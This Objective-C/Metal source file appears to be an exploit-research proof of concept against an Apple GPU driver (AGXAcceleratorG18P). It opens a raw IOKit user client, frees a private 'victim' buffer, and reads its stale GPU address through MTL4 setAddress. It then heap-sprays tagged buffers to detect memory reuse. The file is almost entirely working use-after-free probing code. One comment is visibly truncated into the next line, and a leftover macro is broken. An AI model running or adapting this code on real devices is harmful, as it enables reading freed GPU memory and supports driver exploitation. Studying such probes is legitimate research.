// MTL4_DETACH — swarm-56 §5.1 decisive experiment, MTL4 oracle edition (T8150).
#import <Metal/Metal.h>
#import <IOKit/IOKitLib.h>
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <stdarg.h>

static FILE* lf;
static void logline(const char* fmt,...){char b[2048];va_list ap;va_start(ap,fmt);vsnprintf(b,sizeof b,fmt,ap);va_end(ap);fprintf(stderr,"%s",b);if(lf){fprintf(lf,"%s",b);fflush(lf);}}
static uint64_t readRecoveryCount(void){
    io_service_t acc=IOServiceGetMatchingService(kIOMainPortDefault,IOServiceMatching("AGXAcceleratorG18P"));
    if(!acc) return 0;
    uint64_t rc=0;
    CFTypeRef ref=IORegistryEntryCreateCFProperty(acc,CFSTR("PerformanceStatistics"),kCFAllocatorDefault,0);
    if(ref&&CFGetTypeID(ref)==CFDictionaryGetTypeID()){
        CFNumberRef n=(CFNumberRef)CFDictionaryGetValue((CFDictionaryRef)ref,CFSTR("recoveryCount"));
        if(n) CFNumberGetValue(n,kCFNumberSInt64Type,&rc);
        CFRelease(ref);
    }
    IOObjectRelease(acc);
    return rc;
}
static io_connect_t gRaw=0;
static uint32_t mkRes(uint64_t* gvaOut,uint64_t* cpuOut){
    uint8_t rIn[0x100]={0};
    const uint8_t bb[]={0,0,0,0,0,0,0,0, 1,0,1,0,1,0,0,0, 1,1,0,1,0x30,0x04};
    memcpy(rIn,bb,sizeof(bb));
    uint64_t sz=0x40000;
    *(uint64_t*)(rIn+0x28)=sz; *(uint64_t*)(rIn+0x38)=sz;
    *(uint64_t*)(rIn+0x40)=sz; *(uint64_t*)(rIn+0x48)=sz;
    uint8_t rOut[0x200]={0}; size_t os=0x200;
    kern_return_t kr=IOConnectCallMethod(gRaw,8,NULL,0,rIn,0x100,NULL,NULL,rOut,&os);
    *gvaOut=*(uint64_t*)rOut; *cpuOut=*(uint64_t*)(rOut+8);
    uint32_t rid=*(uint32_t*)(rOut+0x24);
    logline("mkRes kr=%#x gva=%#llx cpu=%#llx rid=%u\n",kr,(unsigned long long)*gvaOut,(unsigned long long)*cpuOut,rid);
    return rid;
}

    static int parseTagMs(const char* t){const char* p=strchr(t,'=');return p?(int)atoi(p+1):0;}
    #define CLASSIFY2DEF(tag) do{ \
        uint32_t* dp=(uint32_t*)out.contents; int hh=0,zz=0,ss=0,oo=0; \
        for(NSUInteger i3=0;i3<N;i3++){uint32_t v3=dp[i3]; \
            if(v3==(CA|i3))hh++; else if(v3==0)zz++; \
            else if((v3&0xffff0000u)==0x51510000u)ss++; else oo++;} \
        if(hh==0&&zz==(int)N&&firstZero<0)firstZero=parseTagMs(tag); \
        if(ss>0&&firstSpray<0){firstSpray=parseTagMs(tag);} \
        logline("%s hit=%d zero=%d spraytag=%d other=%d w0=%08x\n",(tag),hh,zz,ss,oo,dp[0]); \
    }while(0)
int main(void){@autoreleasepool{
    NSString* docs=NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,NSUserDomainMask,YES).firstObject;
    lf=fopen([[docs stringByAppendingPathComponent:@"mtl4_detach.log"] UTF8String],"w");
    logline("MTL4_DETACH begin - swarm 5.1 decisive experiment on T8150\n");
    uint64_t rec0=readRecoveryCount();
    id<MTLDevice> dev=MTLCreateSystemDefaultDevice();
    if(!dev){logline("no dev\n");fclose(lf);return 1;}
    // raw connection FIRST (before Metal pool builds up: keep arena quiet)
    io_service_t svc=IOServiceGetMatchingService(kIOMainPortDefault,IOServiceMatching("AGXAcceleratorG18P"));
    if(!svc||IOServiceOpen(svc,mach_task_self(),1,&gRaw)!=KERN_SUCCESS){logline("openRaw fail\n");fclose(lf);return 2;}
    if(svc)IOObjectRelease(svc);
    const NSUInteger N=64; const size_t BYTES=N*4;
    const uint32_t CA=0x11110000u, CB=0x22220000u, CC=0xAAAA0000u;

    // pipeline via classic API
    id<MTLCommandQueue> cq=[dev newCommandQueue];
    NSString* src=@"#include <metal_stdlib>\nusing namespace metal;\n"
      "kernel void rd(device const uint* p[[buffer(0)]],device uint* o[[buffer(1)]],uint g[[thread_position_in_grid]]){o[g]=p[g];}\n";
    NSError* err=nil;
    id<MTLLibrary> lib=[dev newLibraryWithSource:src options:nil error:&err];
    if(!lib){logline("lib err: %s\n",err.localizedDescription.UTF8String);return 3;}
    id<MTLComputePipelineState> pso=[dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"rd"] error:&err];
    if(!pso){logline("pso err\n");return 3;}

    // MTL4 objects
    MTL4CommandQueueDescriptor* qd=[[MTL4CommandQueueDescriptor alloc] init];
    id<MTL4CommandQueue> m4q=[dev newMTL4CommandQueueWithDescriptor:qd error:&err];
    if(!m4q){logline("MTL4 queue err: %s\n",err.localizedDescription.UTF8String);return 4;}
    MTL4CommandAllocatorDescriptor* ald=[[MTL4CommandAllocatorDescriptor alloc] init];
    id<MTL4CommandAllocator> alloc=[dev newCommandAllocatorWithDescriptor:ald error:&err];
    if(!alloc){logline("allocator err: %s\n",err.localizedDescription.UTF8String);return 5;}
    MTL4ArgumentTableDescriptor* ad=[[MTL4ArgumentTableDescriptor alloc] init];
    ad.maxBufferBindCount=4;
    id<MTL4ArgumentTable> at=[dev newArgumentTableWithDescriptor:ad error:&err];
    if(!at){logline("argtable err: %s\n",err.localizedDescription.UTF8String);return 5;}

    // buffers
    id<MTLBuffer> v0=[dev newBufferWithLength:BYTES options:MTLResourceStorageModeShared]; // classic-owned ctrl
    id<MTLBuffer> out=[dev newBufferWithLength:BYTES options:MTLResourceStorageModeShared];
    for(NSUInteger i=0;i<N;i++)((uint32_t*)v0.contents)[i]=CC|i;
    MTLGPUAddress v0g=[v0 gpuAddress];
    logline("ctrl v0 gpuAddress=%#llx\n",(unsigned long long)v0g);

    // simpler explicit helper (block above kept only for structure reference)
    #define FIRE(addr, tag) do{ \
        [at setAddress:(addr) atIndex:0]; \
        [at setAddress:(MTLGPUAddress)[out contents] atIndex:0]; \
    }while(0)
    // The setAddress for output: bind out's gpuAddress. Implement concretely:
    MTLGPUAddress outG=[out gpuAddress];
    #define FIRE2(addr) do{ \
        [at setAddress:(addr) atIndex:0]; \
        [at setAddress:outG atIndex:1]; \
        memset(out.contents,0,BYTES); \
        id<MTL4CommandBuffer> cb2=[dev newCommandBuffer]; \
        [cb2 beginCommandBufferWithAllocator:alloc]; \
        { \
            id<MTL4ComputeCommandEncoder> en2=[cb2 computeCommandEncoder]; \
            [en2 setComputePipelineState:pso]; \
            [en2 setArgumentTable:at]; \
            [en2 dispatchThreads:MTLSizeMake(N,1,1) threadsPerThreadgroup:MTLSizeMake(N,1,1)]; \
            [en2 endEncoding]; \
        } \
        [cb2 endCommandBuffer]; \
        [m4q commit:&cb2 count:1 options:nil]; \
        for(int w=0;w<5000;w++){ if(((volatile uint32_t*)out.contents)[0]!=0) break; usleep(10);} \
        usleep(500); \
    }while(0)
    #define CLASSIFY(tag,canexp) do{ \
        uint32_t* dp=(uint32_t*)out.contents; int hh=0,zz=0,oo=0; \
        for(NSUInteger i2=0;i2<N;i2++){uint32_t v2=dp[i2]; \
            if(v2==((canexp)|i2))hh++; else if(v2==0)zz++; else oo++;} \
        logline("%s hit=%d zero=%d other=%d w0=%08x w1=%08x\n",(tag),hh,zz,oo,dp[0],dp[1]); \
    }while(0)

    // E1 calibration: classic-owned buffer via MTL4 setAddress (v0's own gpuAddress)
    // (setResource path needs MTLResourceID; setAddress is the primitive we care about)

    // E-calib: GPU-touch v0 and out ONCE via classic encoder (report 5    // V1: classic MTLBuffer victim, primed via blit, MTL4 raw-read gate
    id<MTLBuffer> stage=[dev newBufferWithLength:BYTES options:MTLResourceStorageModeShared];
    for(NSUInteger i=0;i<N;i++)((uint32_t*)stage.contents)[i]=CA|i;
    __block id<MTLBuffer> victim=[dev newBufferWithLength:BYTES options:MTLResourceStorageModePrivate];
    MTLGPUAddress vG=[victim gpuAddress];
    {id<MTLCommandBuffer> cb=[cq commandBuffer];
     id<MTLBlitCommandEncoder> be=[cb blitCommandEncoder];
     [be copyFromBuffer:stage sourceOffset:0 toBuffer:victim destinationOffset:0 size:BYTES];
     [be endEncoding];[cb commit];[cb waitUntilCompleted];}
    FIRE2(vG); CLASSIFY("V1 victim pre-release (raw read)",CA);
    {uint32_t* dp=(uint32_t*)out.contents; if(dp[0]==(CA|0)){logline("V1 GATE OK — victim readable via MTL4 raw\n");}}
    // V2: release + TIGHT t=0 reads BEFORE any spray allocation
    @autoreleasepool{ victim=nil; }
    logline("V2 released; tight reads (no spray yet)\n");
    {const int tms[]={0,2,10,50,100,250,500,1000};
     for(int i=0;i<8;i++){
        if(i>0) usleep((tms[i]-tms[i-1])*1000);
        char tg[48]; snprintf(tg,sizeof tg,"V2 +%dms",tms[i]);
        FIRE2(vG); CLASSIFY(tg,CA);
        uint64_t r2=readRecoveryCount();
        if(r2!=rec0){logline("V2 ABORT recDelta=%lld\n",(long long)(r2-rec0));break;}
     }}
    id<MTLBuffer> prS2=[dev newBufferWithLength:4096 options:MTLResourceStorageModeShared];
    memset(prS2.contents,0x5a,4096);
    NSMutableArray* spray=[NSMutableArray array];
    int firstZero=-1, firstSpray=-1;
    double t0=(double)clock()/CLOCKS_PER_SEC;
    for(int t=0;t<40;t++){
        // grow spray by 4 buffers of the same size each 100ms tick
        for(int k2=0;k2<4;k2++){
            id<MTLBuffer> S=[dev newBufferWithLength:BYTES options:MTLResourceStorageModePrivate];
            if(!S) break;
            uint32_t tag=0x51510000u|(uint32_t)spray.count;
            for(NSUInteger i=0;i<N;i++)((uint32_t*)stage.contents)[i]=tag|i;
            {id<MTLCommandBuffer> cb=[cq commandBuffer];
             id<MTLBlitCommandEncoder> be=[cb blitCommandEncoder];
             [be copyFromBuffer:stage sourceOffset:0 toBuffer:S destinationOffset:0 size:BYTES];

             [be endEncoding];[cb commit];[cb waitUntilCompleted];}
            [spray addObject:S];
        }
        usleep(100000);
        char tg[48]; snprintf(tg,sizeof tg,"V3 t=%dms",((t+1)*100));
        FIRE2(vG); CLASSIFY2DEF(tg);
        uint64_t r2=readRecoveryCount();
        if(r2!=rec0){logline("V3 ABORT recDelta=%lld\n",(long long)(r2-rec0));break;}
    }
    logline("V3 SUMMARY sprayHeld=%lu firstZero=%dms firstSpray=%dms\n",
            (unsigned long)spray.count,firstZero,firstSpray);
    {id<MTLCommandBuffer> dcb=[cq commandBuffer];(void)dcb;} // keep cq alive
    uint64_t recZ=readRecoveryCount();
    logline("FINAL recovery=%llu delta=%lld\n",(unsigned long long)recZ,(long long)(recZ-rec0));
    IOServiceClose(gRaw);
    fclose(lf);
    return 0;
}}
